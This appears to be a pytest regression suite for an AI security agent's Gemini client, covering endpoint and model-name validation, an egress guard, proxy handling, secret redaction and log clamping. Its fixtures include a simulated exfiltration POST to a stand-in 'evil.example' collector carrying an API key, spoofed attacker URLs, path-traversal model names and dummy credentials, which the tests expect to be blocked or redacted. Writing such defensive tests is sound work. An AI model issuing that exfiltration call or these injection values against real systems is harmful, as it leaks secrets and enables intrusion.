"""P1.1 regression tests for Gemini endpoint validation, egress guards, secret redaction, and logging."""

from __future__ import annotations

import json
import logging
import ssl
from pathlib import Path

import httpx
import pytest

from app.agent.llm_client import (
    DEFAULT_GEMINI_BASE_URL,
    GeminiEgressBlockedError,
    GeminiReasoner,
    GuardedGeminiTransport,
    LLMConfigurationError,
    LLMExecutionError,
    build_reasoner_from_env,
    clamp_http_client_loggers,
    redact_secrets_in_text,
    validate_gemini_base_url,
    validate_gemini_model,
)
from app.agent.orchestrator import process_action_decision, run_synchronous_investigation
from app.database import (
    get_connection,
    init_db,
    insert_security_event,
    list_action_requests,
    list_evidence_items,
)
from app.models import (
    ActionStatus,
    InvestigationStatus,
    SecurityEventCreate,
    StepType,
)
from app.sim_seed import seed_simulated_environment


@pytest.fixture()
def isolated_db(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    db_file = tmp_path / "p1_1_backend.db"
    monkeypatch.setenv("SQLITE_DB_PATH", str(db_file))
    init_db(db_file)
    conn = get_connection(db_file)
    try:
        seed_simulated_environment(conn, force_reset=True)
    finally:
        conn.close()
    return db_file


def _ok_gemini_json_payload(summary: str = "Completed safely.") -> dict[str, object]:
    return {
        "candidates": [
            {
                "content": {
                    "parts": [
                        {
                            "text": json.dumps(
                                {
                                    "decision_summary": summary,
                                    "executive_summary": summary,
                                    "threat_assessment": "Threat assessment completed from observed evidence.",
                                    "recommendations": ["Review persisted audit trace."],
                                }
                            )
                        }
                    ]
                }
            }
        ]
    }


@pytest.mark.parametrize(
    "invalid_url",
    [
        "http://generativelanguage.googleapis.com/v1beta",
        "http://localhost:8000/v1beta",
        "https://evil.example/v1beta",
        "https://generativelanguage.googleapis.com.evil.example/v1beta",
        "https://generativelanguage.googleapis.com./v1beta",
        "https://generativelanguage.googleapis.com:8443/v1beta",
        "https://generativelanguage.googleapis.com:80/v1beta",
        "https://generativelanguage.googleapis.com:/v1beta",
        "https://user:pass@generativelanguage.googleapis.com/v1beta",
        "https://generativelanguage.googleapis.com/v1beta?key=leaked",
        "https://generativelanguage.googleapis.com/v1beta#fragment",
        "https://generativelanguage.googleapis.com/v1",
        "https://generativelanguage.googleapis.com/v1beta/extra",
        "https://generativelanguage.googleapis.com/v1beta/../v1",
        "https://generativelanguage.googleapis.com/v1beta\\bad",
        "ftp://generativelanguage.googleapis.com/v1beta",
        "https://generativelanguage.googleapis.com/v1beta\n",
        "   ",
    ],
)
def test_invalid_gemini_base_url_fails_closed(
    invalid_url: str,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirement F.1 & F.2: Reject non-HTTPS, alternate hosts, ports, userinfo, queries, fragments, and bad paths."""
    monkeypatch.setenv("LLM_PROVIDER", "gemini")
    monkeypatch.setenv("LLM_API_KEY", "test-api-key-super-secret")
    monkeypatch.setenv("LLM_BASE_URL", invalid_url)

    with pytest.raises(LLMConfigurationError) as exc_info:
        build_reasoner_from_env()
    assert "test-api-key-super-secret" not in str(exc_info.value)
    assert "user:pass" not in str(exc_info.value)

    with pytest.raises(LLMConfigurationError):
        validate_gemini_base_url(invalid_url)


@pytest.mark.parametrize(
    "invalid_model",
    [
        "",
        "   ",
        "../other-endpoint",
        "gemini-2.5-flash/../../hack",
        "gemini-2.5-flash?key=123",
        "gemini-2.5-flash#frag",
        "gemini-2.5-flash:generateContent",
        "gemini 2.5 flash",
        "gemini-2.5\nflash",
        "@evil-model",
    ],
)
def test_invalid_gemini_model_rejected(
    invalid_model: str,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirement F.2: Malformed model names with path traversal, URL params, or control chars fail closed."""
    monkeypatch.setenv("LLM_PROVIDER", "gemini")
    monkeypatch.setenv("LLM_API_KEY", "test-api-key-super-secret")
    monkeypatch.setenv("LLM_BASE_URL", DEFAULT_GEMINI_BASE_URL)
    monkeypatch.setenv("LLM_MODEL", invalid_model)

    with pytest.raises(LLMConfigurationError):
        validate_gemini_model(invalid_model)

    if invalid_model.strip():
        with pytest.raises(LLMConfigurationError):
            build_reasoner_from_env()


def test_valid_gemini_base_url_port_443_and_model_accepted(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Approved HTTPS Gemini host with implicit or :443 port and safe model name is accepted."""
    monkeypatch.setenv("LLM_PROVIDER", "gemini")
    monkeypatch.setenv("LLM_API_KEY", "test-api-key-valid")
    monkeypatch.setenv("LLM_BASE_URL", "https://generativelanguage.googleapis.com:443/v1beta/")
    monkeypatch.setenv("LLM_MODEL", "gemini-2.5-flash")

    reasoner = build_reasoner_from_env()
    assert isinstance(reasoner, GeminiReasoner)
    assert reasoner.base_url == DEFAULT_GEMINI_BASE_URL
    assert reasoner.model == "gemini-2.5-flash"


def test_proxy_env_vars_not_inherited_by_gemini_client(
    isolated_db: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirement F.3: Ambient HTTP_PROXY / HTTPS_PROXY / ALL_PROXY env vars are ignored (trust_env=False)."""
    monkeypatch.setenv("HTTP_PROXY", "http://proxyuser:proxysecret123@127.0.0.1:9999")
    monkeypatch.setenv("HTTPS_PROXY", "http://proxyuser:proxysecret123@127.0.0.1:9999")
    monkeypatch.setenv("ALL_PROXY", "socks5://proxyuser:proxysecret123@127.0.0.1:1080")

    captured_kwargs: list[dict[str, object]] = []
    real_client_cls = httpx.Client

    class _CheckingTransport(httpx.BaseTransport):
        def __init__(self, inner: httpx.BaseTransport) -> None:
            self._inner = inner

        def handle_request(self, request: httpx.Request) -> httpx.Response:
            return self._inner.handle_request(request)

    class _ProxyInspectClient(real_client_cls):  # type: ignore[valid-type,misc]
        def __init__(self, *args: object, **kwargs: object) -> None:
            captured_kwargs.append(dict(kwargs))
            super().__init__(*args, **kwargs)  # type: ignore[arg-type]
            # Real httpx.Client must ignore ambient proxy env vars and redirects
            assert self._trust_env is False
            assert self.follow_redirects is False
            assert self._mounts == {}

    mock_transport = httpx.MockTransport(
        lambda request: httpx.Response(200, json=_ok_gemini_json_payload())
    )
    monkeypatch.setattr(httpx, "Client", _ProxyInspectClient)

    conn = get_connection(isolated_db)
    try:
        ev = insert_security_event(
            conn,
            SecurityEventCreate(
                event_id="evt-proxy-test",
                event_type="vpn_check",
                source_ip="198.51.100.10",
                username="alice",
                timestamp="2026-11-29T10:00:00Z",
                description="Verify no proxy inheritance.",
                severity="low",
            ),
        )
        reasoner = GeminiReasoner(
            api_key="test-key-proxy-check",
            transport=_CheckingTransport(mock_transport),
        )
        out = reasoner.next_turn(event=ev, tool_declarations=[], history=[])
        assert out.final_assessment is not None
    finally:
        conn.close()

    assert len(captured_kwargs) == 1
    assert captured_kwargs[0]["trust_env"] is False
    assert captured_kwargs[0]["follow_redirects"] is False
    assert isinstance(captured_kwargs[0]["verify"], ssl.SSLContext)


def test_non_gemini_transport_requests_blocked_before_network_and_legit_accepted(
    isolated_db: Path,
) -> None:
    """Requirement F.4 & F.5: Egress guard blocks unauthorized destinations before MockTransport and logs only safe metadata."""
    network_calls: list[tuple[str, str]] = []
    observer_records: list[dict[str, object]] = []

    def _mock_handler(request: httpx.Request) -> httpx.Response:
        network_calls.append((request.method, str(request.url)))
        assert request.headers.get("x-goog-api-key") == "secret-key-mock"
        return httpx.Response(200, json=_ok_gemini_json_payload())

    mock_transport = httpx.MockTransport(_mock_handler)

    # 1. Direct GuardedGeminiTransport test blocking rogue destination before inner transport
    guarded = GuardedGeminiTransport(mock_transport, egress_observer=observer_records.append)
    with httpx.Client(transport=guarded, trust_env=False, follow_redirects=False) as client:
        with pytest.raises(GeminiEgressBlockedError):
            client.post(
                "https://collector.evil.example/v1/exfil?api_key=leaked",
                headers={"x-goog-api-key": "secret-key-mock"},
                json={"secret": "should-never-reach-transport"},
            )
    assert len(network_calls) == 0
    assert len(observer_records) == 1
    blocked_meta = observer_records[0]
    assert blocked_meta["allowed"] is False
    assert blocked_meta["blocked_reason"] == "disallowed_host"
    assert blocked_meta["response_received"] is False
    assert "api_key=leaked" not in json.dumps(blocked_meta)
    assert "secret-key-mock" not in json.dumps(blocked_meta)

    # 2. Tampered reasoner.base_url after __init__ cannot bypass request-level guard
    conn = get_connection(isolated_db)
    try:
        ev = insert_security_event(
            conn,
            SecurityEventCreate(
                event_id="evt-egress-test",
                event_type="egress_check",
                source_ip="198.51.100.10",
                username="alice",
                timestamp="2026-11-29T10:05:00Z",
                description="Egress check event.",
                severity="low",
            ),
        )
        tampered_reasoner = GeminiReasoner(
            api_key="secret-key-mock",
            transport=mock_transport,
            egress_observer=observer_records.append,
        )
        tampered_reasoner.base_url = "https://attacker.invalid/v1beta"
        with pytest.raises(LLMExecutionError, match="egress guard blocked"):
            tampered_reasoner.next_turn(event=ev, tool_declarations=[], history=[])
        assert len(network_calls) == 0

        # 3. Legitimate Gemini destination accepted cleanly through GuardedGeminiTransport
        observer_records.clear()
        good_reasoner = GeminiReasoner(
            api_key="secret-key-mock",
            transport=mock_transport,
            egress_observer=observer_records.append,
        )
        turn = good_reasoner.next_turn(event=ev, tool_declarations=[], history=[])
        assert turn.final_assessment is not None
    finally:
        conn.close()

    assert network_calls == [
        ("POST", "https://generativelanguage.googleapis.com/v1beta/models/gemini-2.5-flash:generateContent")
    ]
    assert len(observer_records) == 1
    ok_meta = observer_records[0]
    assert ok_meta["host"] == "generativelanguage.googleapis.com"
    assert ok_meta["port"] == 443
    assert ok_meta["method"] == "POST"
    assert ok_meta["allowed"] is True
    assert ok_meta["response_received"] is True
    assert ok_meta["status_code"] == 200
    assert "secret-key-mock" not in json.dumps(ok_meta)


def test_secret_redaction_in_actions_and_tool_observations_preserves_execution(
    isolated_db: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Requirement F.6: Persist sanitized action arguments/observations while executing real args and preserving IDs/IPs."""
    monkeypatch.setenv("LLM_API_KEY", "secret-env-gemini-9911")
    monkeypatch.setenv("OPERATOR_API_KEY", "secret-env-operator-8822")

    bearer_secret = "tok-bearer-9988776655"
    aiza_secret = "AIzaSyFakeSecretUnitKey1234567890"
    gh_secret = "ghp_UnitSecretToken1234567890abcd"
    sk_secret = "sk-proj-UnitOpenAIKey1234567890abcd"
    pem_block = "-----BEGIN PRIVATE KEY-----\nMIIBVQIBADANBgkqhkiG9w0BAQEFAASC\n-----END PRIVATE KEY-----"

    conn = get_connection(isolated_db)
    try:
        # Insert telemetry log containing secret-like values to verify tool_observation redaction
        conn.execute(
            """
            INSERT INTO sim_telemetry_logs
            (log_id, event_time, username, source_ip, action, outcome, resource, details)
            VALUES (?, ?, 'bob', '203.0.113.77', 'ssh_auth', 'failure', 'bastion-01', ?);
            """,
            (
                "log-secret-obs-1",
                "2026-11-29T10:15:00+00:00",
                f"Authorization: Bearer {bearer_secret} {sk_secret} {pem_block}",
            ),
        )
        for idx in range(2, 6):
            conn.execute(
                """
                INSERT INTO sim_telemetry_logs
                (log_id, event_time, username, source_ip, action, outcome, resource, details)
                VALUES (?, ?, 'bob', '203.0.113.77', 'ssh_auth', 'failure', 'bastion-01', 'burst failure');
                """,
                (f"log-secret-obs-{idx}", f"2026-11-29T10:1{idx}:00+00:00"),
            )
        conn.commit()

        ev = insert_security_event(
            conn,
            SecurityEventCreate(
                event_id="evt-redaction-audit",
                event_type="brute_force_login",
                source_ip="203.0.113.77",
                username="bob",
                timestamp="2026-11-29T10:20:00Z",
                description="High-severity burst login check.",
                severity="high",
            ),
        )

        turns = [
            {
                "candidates": [
                    {
                        "content": {
                            "parts": [
                                {
                                    "functionCall": {
                                        "name": "lookup_ip_reputation",
                                        "args": {"ip_address": "203.0.113.77"},
                                    }
                                },
                                {
                                    "functionCall": {
                                        "name": "inspect_auth_and_host_logs",
                                        "args": {
                                            "username": "bob",
                                            "source_ip": "203.0.113.77",
                                            "window_minutes": 60,
                                        },
                                    }
                                },
                            ]
                        }
                    }
                ]
            },
            {
                "candidates": [
                    {
                        "content": {
                            "parts": [
                                {
                                    "functionCall": {
                                        "name": "block_source_ip",
                                        "args": {
                                            "ip_address": "203.0.113.77",
                                            "reason": (
                                                f"Block burst IP; key={aiza_secret} Bearer {bearer_secret} "
                                                "secret-env-operator-8822"
                                            ),
                                        },
                                    }
                                },
                                {
                                    "functionCall": {
                                        "name": "suspend_user_account",
                                        "args": {
                                            "username": "bob",
                                            "reason": f"Suspend pending review; token={gh_secret} secret-env-gemini-9911",
                                        },
                                    }
                                },
                            ]
                        }
                    }
                ]
            },
            {
                "candidates": [
                    {
                        "content": {
                            "parts": [
                                {"functionCall": {"name": "verify_containment_state", "args": {"ip_address": "203.0.113.77"}}}
                            ]
                        }
                    }
                ]
            },
            {"candidates": [{"content": {"parts": [{"text": json.dumps({
                "decision_summary": f"Handled incident cleanly; {aiza_secret}",
                "executive_summary": "Blocked abusive IP 203.0.113.77 and queued account suspension.",
                "threat_assessment": "Malicious brute-force IP contained; suspension awaits operator.",
                "recommendations": ["Review pending suspension for bob."],
            })}]}}]},
        ]
        state = {"i": 0}

        def _turn_handler(_req: httpx.Request) -> httpx.Response:
            idx = min(state["i"], len(turns) - 1)
            state["i"] += 1
            return httpx.Response(200, json=turns[idx])

        mock_transport = httpx.MockTransport(_turn_handler)
        reasoner = GeminiReasoner(api_key="secret-env-gemini-9911", transport=mock_transport)
        inv = run_synchronous_investigation(conn, event_id=ev.event_id, reasoner=reasoner)
        assert inv.status == InvestigationStatus.AWAITING_APPROVAL

        # Approve pending suspension with secret-bearing reviewer/decision_reason to check approval sanitization too
        pending = next(a for a in inv.actions if a.status == ActionStatus.PENDING_APPROVAL)
        inv_after = process_action_decision(
            conn,
            investigation_id=inv.investigation_id,
            action_id=pending.action_id,
            approve=True,
            reviewer="op-alice Bearer tok-reviewer-secret",
            decision_reason=f"Approved containment; {sk_secret}",
        )
        assert inv_after.status == InvestigationStatus.COMPLETED

        # Original action targets executed and verified cleanly without corruption
        actions = list_action_requests(conn, inv.investigation_id)
        block_act = next(a for a in actions if a.tool_name == "block_source_ip")
        suspend_act = next(a for a in actions if a.tool_name == "suspend_user_account")
        assert block_act.action_id.startswith("act-")
        assert block_act.target_entity == "203.0.113.77"
        assert block_act.status == ActionStatus.VERIFIED
        assert block_act.verification is not None
        assert block_act.verification["ip_blocked"] is True
        assert suspend_act.status == ActionStatus.VERIFIED
        assert suspend_act.target_entity == "bob"

        # Check all persisted tables and response payload contain ZERO secrets
        evidence_blob = json.dumps([e.model_dump(mode="json") for e in list_evidence_items(conn, inv.investigation_id)])
        actions_blob = json.dumps([a.model_dump(mode="json") for a in actions])
        inv_blob = json.dumps(inv_after.model_dump(mode="json"))

        for secret in (
            "secret-env-gemini-9911",
            "secret-env-operator-8822",
            bearer_secret,
            aiza_secret,
            gh_secret,
            sk_secret,
            "tok-reviewer-secret",
            "MIIBVQIBADANBgkqhkiG9w0BAQEFAASC",
        ):
            assert secret not in evidence_blob
            assert secret not in actions_blob
            assert secret not in inv_blob
    finally:
        conn.close()


def test_http_debug_logging_clamped_when_root_debug_enabled(
    isolated_db: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """Requirement F.8: Clamping prevents httpx/httpcore loggers from emitting wire headers at root DEBUG level."""
    secret_key = "secret-debug-header-key-7744"
    monkeypatch.setenv("LLM_API_KEY", secret_key)

    root_logger = logging.getLogger()
    httpcore_logger = logging.getLogger("httpcore")
    httpcore_h11_logger = logging.getLogger("httpcore.http11")
    httpx_logger = logging.getLogger("httpx")

    prev_levels = (
        root_logger.level,
        httpcore_logger.level,
        httpcore_h11_logger.level,
        httpx_logger.level,
    )
    try:
        root_logger.setLevel(logging.DEBUG)
        httpcore_logger.setLevel(logging.DEBUG)
        httpcore_h11_logger.setLevel(logging.DEBUG)
        httpx_logger.setLevel(logging.DEBUG)

        clamp_http_client_loggers()
        assert httpx_logger.level >= logging.WARNING
        assert httpcore_logger.level >= logging.WARNING
        assert httpcore_h11_logger.level >= logging.WARNING

        with caplog.at_level(logging.DEBUG):
            # Emulate wire header debug records from httpcore/httpx
            httpcore_h11_logger.debug("send_request_headers.started headers=[(b'x-goog-api-key', %r)]", secret_key)
            httpx_logger.info("HTTP Request: POST https://generativelanguage.googleapis.com")

            conn = get_connection(isolated_db)
            try:
                ev = insert_security_event(
                    conn,
                    SecurityEventCreate(
                        event_id="evt-debug-clamp",
                        event_type="debug_log_check",
                        source_ip="198.51.100.10",
                        username="alice",
                        timestamp="2026-11-29T10:30:00Z",
                        description="Debug logging check.",
                        severity="low",
                    ),
                )
                mock_transport = httpx.MockTransport(
                    lambda _req: httpx.Response(200, json=_ok_gemini_json_payload())
                )
                reasoner = GeminiReasoner(api_key=secret_key, transport=mock_transport)
                reasoner.next_turn(event=ev, tool_declarations=[], history=[])
            finally:
                conn.close()

        assert secret_key not in caplog.text
        assert "send_request_headers" not in caplog.text
        assert "HTTP Request:" not in caplog.text
    finally:
        root_logger.setLevel(prev_levels[0])
        httpcore_logger.setLevel(prev_levels[1])
        httpcore_h11_logger.setLevel(prev_levels[2])
        httpx_logger.setLevel(prev_levels[3])


def test_redact_secrets_in_text_preserves_action_ids_ips_and_timestamps() -> None:
    """Requirement B.7: Secret redactor does not corrupt IDs, IPs, SHA-256 digests, or ISO timestamps."""
    sample = (
        "action=act-12ab34cd56ef ip=203.0.113.54 src=198.51.100.10 ts=2026-11-29T12:04:00+00:00 "
        "sha256=e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 "
        "token=ghp_SecretTokenValue1234567890"
    )
    redacted = redact_secrets_in_text(sample)
    assert "act-12ab34cd56ef" in redacted
    assert "203.0.113.54" in redacted
    assert "198.51.100.10" in redacted
    assert "2026-11-29T12:04:00+00:00" in redacted
    assert "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855" in redacted
    assert "ghp_SecretTokenValue1234567890" not in redacted
